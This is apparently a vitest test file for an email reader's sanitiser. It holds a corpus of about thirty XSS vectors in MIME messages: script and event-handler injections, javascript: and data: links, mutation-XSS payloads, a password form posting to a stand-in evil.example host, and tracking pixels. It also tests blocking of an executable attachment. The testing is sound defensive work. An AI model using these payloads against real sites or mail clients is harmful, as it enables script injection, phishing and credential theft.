// @vitest-environment jsdom
/**
 * XSS corpus for the browser reader (REVIEW.md §A1). Every vector is wrapped in a real MIME
 * message, parsed by postal-mime and sanitised by the same parseMessage() the app uses, and
 * the resulting srcdoc is inspected as a DOM. The iframe sandbox (no allow-scripts, no
 * allow-same-origin) and the CSP meta are the second and third layers; this test pins the
 * first one, and the e2e smoke pins the sandbox attribute in a real browser.
 */
import { beforeAll, describe, expect, test } from "vitest";
import { parseMessage } from "./tempReader";

beforeAll(() => {
  // jsdom has no blob URLs; attachments only need a placeholder
  (URL as unknown as { createObjectURL: (b: Blob) => string }).createObjectURL ??= () => "blob:test/1";
});

const VECTORS: [string, string][] = [
  ["script tag", `<script>alert(1)</script><p>hi</p>`],
  ["img onerror", `<img src=x onerror=alert(1)>`],
  ["svg onload", `<svg onload=alert(1)><circle r=1 /></svg>`],
  ["svg script", `<svg><script>alert(1)</script></svg>`],
  ["svg animate href", `<svg><a><animate attributeName=href values=javascript:alert(1) /><text y=20>x</text></a></svg>`],
  ["svg use external", `<svg><use href="https://evil.example/x.svg#a"/></svg>`],
  ["javascript href", `<a href="javascript:alert(1)">x</a>`],
  ["entity-obfuscated javascript", `<a href="jav&#x09;ascript:alert(1)">x</a><a href="&#106;avascript:alert(1)">y</a>`],
  ["leading-space javascript", `<a href="  javascript:alert(1)">x</a>`],
  ["vbscript href", `<a href="vbscript:msgbox(1)">x</a>`],
  ["data html href", `<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>`],
  ["area javascript", `<map name=m><area shape=rect coords=0,0,9,9 href="javascript:alert(1)"></map><img usemap=#m src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">`],
  ["iframe", `<iframe src="https://evil.example"></iframe><iframe srcdoc="<script>alert(1)</script>"></iframe>`],
  ["object/embed", `<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x">`],
  ["form phishing", `<form action="https://evil.example/steal"><input name=pw type=password><button formaction="https://evil.example">Go</button></form>`],
  ["meta refresh", `<meta http-equiv="refresh" content="0;url=https://evil.example">`],
  ["base hijack", `<base href="https://evil.example/">`],
  ["link stylesheet", `<link rel=stylesheet href="https://evil.example/x.css">`],
  ["body onload", `<body onload=alert(1)><p>x</p></body>`],
  ["details ontoggle", `<details open ontoggle=alert(1)><summary>x</summary></details>`],
  ["video source onerror", `<video><source onerror=alert(1)></video>`],
  ["mXSS math/style", `<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>`],
  ["mXSS noscript", `<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>`],
  ["template script", `<template><script>alert(1)</script></template>`],
  ["closing html then script", `</body></html><script>alert(1)</script>`],
  ["tracking ping/srcset", `<a href="https://ok.example" ping="https://track.example/p">x</a><img srcset="https://track.example/p.gif 1x" src="https://track.example/p.gif">`],
  ["css background tracker", `<div style="background:url(https://track.example/bg.gif)">x</div>`],
  ["style import", `<style>@import url(https://track.example/x.css); body{background:url(https://track.example/b.gif)}</style><p>x</p>`],
  ["data attribute", `<div data-x="1" onclick="alert(1)">x</div>`],
  ["xlink href", `<svg><a xlink:href="javascript:alert(1)"><text y=20>x</text></a></svg>`],
  ["formaction on non-form", `<button formaction="javascript:alert(1)">x</button>`],
  ["srcdoc injection attempt", `"></iframe><script>alert(1)</script>`],
];

function mime(html: string, extra = ""): Uint8Array {
  const body = [
    "From: Sender <a@example.com>",
    "To: mint.otter.7xk2q9@sunbox.example",
    "Subject: test",
    "MIME-Version: 1.0",
    extra || "Content-Type: text/html; charset=utf-8",
    "",
    html,
    "",
  ].join("\r\n");
  return bytes(body);
}

/** jsdom's TextEncoder returns a foreign-realm Uint8Array that postal-mime silently ignores. */
function bytes(s: string): Uint8Array {
  return new Uint8Array(Buffer.from(s, "utf8"));
}

const URL_ATTRS = ["href", "src", "action", "formaction", "xlink:href", "background", "poster", "data", "usemap"];

function assertClean(srcdoc: string, showImages = false) {
  const doc = new DOMParser().parseFromString(srcdoc, "text/html");
  const csp = doc.querySelector('meta[http-equiv="Content-Security-Policy"]')?.getAttribute("content") || "";
  expect(csp).toContain("default-src 'none'");
  expect(csp).not.toMatch(/script-src/);
  if (!showImages) expect(csp).not.toMatch(/img-src[^;]*https:/);
  // only the reader's own <meta> and <base target=_blank> may live in head
  expect(doc.querySelectorAll("head meta").length).toBe(2);
  expect(doc.querySelector("base")?.getAttribute("href")).toBeNull();
  const body = doc.body;
  expect(body.querySelectorAll("script, iframe, frame, object, embed, form, input, button, textarea, select, meta, link, base").length).toBe(0);
  for (const el of Array.from(body.querySelectorAll("*"))) {
    for (const a of Array.from(el.attributes)) {
      expect(a.name.toLowerCase().startsWith("on"), `${el.tagName} ${a.name}`).toBe(false);
      expect(a.name.toLowerCase().startsWith("data-"), `${el.tagName} ${a.name}`).toBe(false);
      if (URL_ATTRS.includes(a.name.toLowerCase())) {
        // eslint-disable-next-line no-control-regex -- strip control chars a browser ignores in URLs
        const v = a.value.replace(/[\s\u0000-\u001f]/g, "").toLowerCase();
        expect(v, `${el.tagName} ${a.name}=${a.value}`).not.toMatch(/^(javascript|vbscript|data:text|data:application)/);
        if (!showImages) expect(v, `${el.tagName} ${a.name}`).not.toContain("track.example");
      }
      if (a.name === "ping" || a.name === "srcset") throw new Error(`${a.name} survived`);
      if (a.name === "style" && !showImages) expect(a.value).not.toMatch(/url\(/i);
    }
    if (el.tagName === "A" || el.tagName === "AREA") {
      if (el.getAttribute("href")) {
        expect(el.getAttribute("target")).toBe("_blank");
        expect(el.getAttribute("rel")).toContain("noopener");
      }
    }
  }
}

describe("reader sanitiser: XSS corpus", () => {
  test.each(VECTORS)("%s", async (_name, html) => {
    const p = await parseMessage(mime(`<div>CORPUS-MARK ${html}</div>`), false);
    // the message really was parsed and rendered (guards against a vacuous pass)
    expect(new DOMParser().parseFromString(p.srcdoc, "text/html").body.textContent).toContain("CORPUS-MARK");
    assertClean(p.srcdoc);
  });

  test("whole corpus in one message, images allowed: still no script surface", async () => {
    const p = await parseMessage(mime(VECTORS.map(([, h]) => h).join("\n")), true);
    assertClean(p.srcdoc, true);
    expect(p.srcdoc).toMatch(/img-src data: https:/);
  });

  test("remote images are replaced and counted; cid images inline as data:", async () => {
    const boundary = "b1";
    const raw = [
      "From: a@example.com",
      "To: x@sunbox.example",
      "Subject: imgs",
      "MIME-Version: 1.0",
      `Content-Type: multipart/related; boundary="${boundary}"`,
      "",
      `--${boundary}`,
      "Content-Type: text/html; charset=utf-8",
      "",
      `<p><img src="https://track.example/a.gif"><img src="http://track.example/b.gif"><img src="cid:logo@x"></p>`,
      `--${boundary}`,
      "Content-Type: image/png",
      "Content-ID: <logo@x>",
      "Content-Transfer-Encoding: base64",
      "",
      "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==",
      `--${boundary}--`,
      "",
    ].join("\r\n");
    const p = await parseMessage(bytes(raw), false);
    expect(p.blockedImages).toBe(2);
    const doc = new DOMParser().parseFromString(p.srcdoc, "text/html");
    const srcs = Array.from(doc.querySelectorAll("img")).map((i) => i.getAttribute("src") || "");
    expect(srcs.filter((s) => s.startsWith("data:image/png")).length).toBe(1);
    expect(srcs.some((s) => s.includes("track.example"))).toBe(false);
  });

  test("plain-text mail is escaped and only http(s) URLs become links", async () => {
    const text = `Hi <script>alert(1)</script> & <b>bold</b>\r\nGo https://ok.example/a?b=1&c=2 or javascript:alert(1) "https://x.example/"onmouseover="alert(1)`;
    const p = await parseMessage(mime(text, "Content-Type: text/plain; charset=utf-8"), false);
    assertClean(p.srcdoc);
    const doc = new DOMParser().parseFromString(p.srcdoc, "text/html");
    expect(doc.body.querySelector("pre")!.textContent).toContain("<script>alert(1)</script>");
    const hrefs = Array.from(doc.querySelectorAll("a")).map((a) => a.getAttribute("href"));
    expect(hrefs).toEqual(["https://ok.example/a?b=1&c=2", "https://x.example/"]);
  });

  test("executable attachments are blocked, others download as octet-stream", async () => {
    const b = "bb";
    const raw = [
      "From: a@example.com",
      "To: x@sunbox.example",
      "Subject: att",
      "MIME-Version: 1.0",
      `Content-Type: multipart/mixed; boundary="${b}"`,
      "",
      `--${b}`,
      "Content-Type: text/plain",
      "",
      "see attached",
      `--${b}`,
      'Content-Type: application/octet-stream; name="invoice.pdf.exe"',
      'Content-Disposition: attachment; filename="invoice.pdf.exe"',
      "Content-Transfer-Encoding: base64",
      "",
      "TVqQAAMAAAAEAAAA",
      `--${b}`,
      'Content-Type: text/html; name="page.html"',
      'Content-Disposition: attachment; filename="page.html"',
      "",
      "<script>alert(1)</script>",
      `--${b}--`,
      "",
    ].join("\r\n");
    const p = await parseMessage(bytes(raw), false);
    const exe = p.attachments.find((a) => a.name === "invoice.pdf.exe")!;
    const html = p.attachments.find((a) => a.name === "page.html")!;
    expect(exe.blocked).toBe(true);
    expect(exe.url).toBeNull();
    expect(html.blocked).toBe(false);
    expect(html.url).toBeTruthy();
  });
});
